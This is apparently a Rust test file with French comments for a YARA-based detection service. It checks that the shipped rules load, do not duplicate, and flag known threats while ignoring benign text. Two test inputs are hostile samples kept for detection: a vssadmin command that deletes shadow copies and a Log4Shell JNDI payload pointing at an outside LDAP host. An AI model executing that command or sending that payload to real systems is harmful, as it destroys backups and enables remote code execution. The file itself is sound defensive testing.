//! Le chargeur de règles est un point de défaillance unique : `YaraEngine::load_dir`
//! propage `Err` jusqu'à `State::new`, donc **un seul fichier `.yar` mal formé
//! empêche `aegis-service` de démarrer**, et l'erreur ne remplit aucune interface.
//!
//! Ces tests chargent le contenu réellement livré dans `data/` : ils transforment
//! ce panne-silencieuse en échec de CI explicite. Écrits après la correction du
//! 2026-11-28 (`condition:` sur la ligne suivante, que le parseur ne sait pas lire).

use std::path::{Path, PathBuf};

use aegis_yara::YaraEngine;

fn repo_rules_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../data/rules")
}

#[test]
fn shipped_yara_rules_load_without_error() {
    let dir = repo_rules_dir();
    assert!(
        dir.is_dir(),
        "répertoire de règles absent : {}",
        dir.display()
    );
    let engine = YaraEngine::load_dir(&dir).unwrap_or_else(|error| {
        panic!("data/rules refuse de charger ({error}) : le service ne démarrerait pas")
    });
    assert!(
        engine.rule_count() >= 50,
        "seulement {} règle(s) chargée(s) : le corpus livré est censé en contenir davantage",
        engine.rule_count()
    );
    assert!(
        engine.rule_files() >= 4,
        "fichiers .yar attendus : {}",
        engine.rule_files()
    );
}

#[test]
fn a_single_marker_yields_a_single_hit() {
    // Deux règles au même motif dans des fichiers différents produiraient deux menaces
    // portant le même `rule_id`, que `Engine::scan_bytes` déduplique : la seconde
    // règle deviendrait invisible. Le corpus doit donc rester sans doublon.
    let engine = YaraEngine::load_dir(&repo_rules_dir()).expect("chargement data/rules");
    let mut ids = engine
        .scan(b"vssadmin delete shadows /for=c: /all")
        .expect("scan");
    let before = ids.len();
    ids.sort();
    ids.dedup();
    assert_eq!(ids.len(), before, "identifiants dupliqués sur ce vecteur");
}

#[test]
fn ransomware_command_line_marker_matches() {
    let engine = YaraEngine::load_dir(&repo_rules_dir()).expect("chargement data/rules");
    let hits = engine
        .scan(b"batch file: vssadmin.exe delete shadows /for=c: /all /quiet")
        .expect("scan");
    assert!(
        hits.iter()
            .any(|id| id.contains("Shadow") || id.contains("Vssadmin")),
        "la suppression des copies d'ombre doit être détectée, obtenu : {hits:?}"
    );
}

#[test]
fn log4shell_payload_matches() {
    let engine = YaraEngine::load_dir(&repo_rules_dir()).expect("chargement data/rules");
    let hits = engine
        .scan(b"GET /h4t?t=${jndi:ldap://198.51.100.7:1389/a} HTTP/1.1")
        .expect("scan");
    assert!(
        hits.iter().any(|id| id.contains("Log4Shell")),
        "charge utile CVE-2021-44228 non reconnue, obtenu : {hits:?}"
    );
}

#[test]
fn benign_document_does_not_match() {
    // Un fichier texte ordinaire ne doit déclencher AUCUNE règle : c'est le test de
    // non-régression du taux de faux positifs du corpus, le plus rentable à garder vert.
    let engine = YaraEngine::load_dir(&repo_rules_dir()).expect("chargement data/rules");
    let samples: &[&[u8]] = &[
        b"Recettes de famille\n\n1. Faire chauffer le four a 180 degres.\n2. Melanger la farine et le sucre.\n",
        b"Invoice 2026-114 Total: 1 240,00 EUR Due date: 2026-12-15 Thank you for your business.\n",
        b"# Notes projet\n\nRelever les mesures, puis evaluer les resultats avec l'equipe.\n",
        b"name,age,city\nCamille,31,Lyon\nYanis,27,Rennes\n",
        b"<!DOCTYPE html><html><head><title>Mairie</title></head><body><h1>Horaires</h1><p>Ouvert du lundi au vendredi.</p></body></html>\n",
    ];
    for sample in samples {
        let hits = engine.scan(sample).expect("scan");
        assert!(
            hits.is_empty(),
            "faux positif sur un contenu inoffensif : {hits:?}"
        );
    }
}
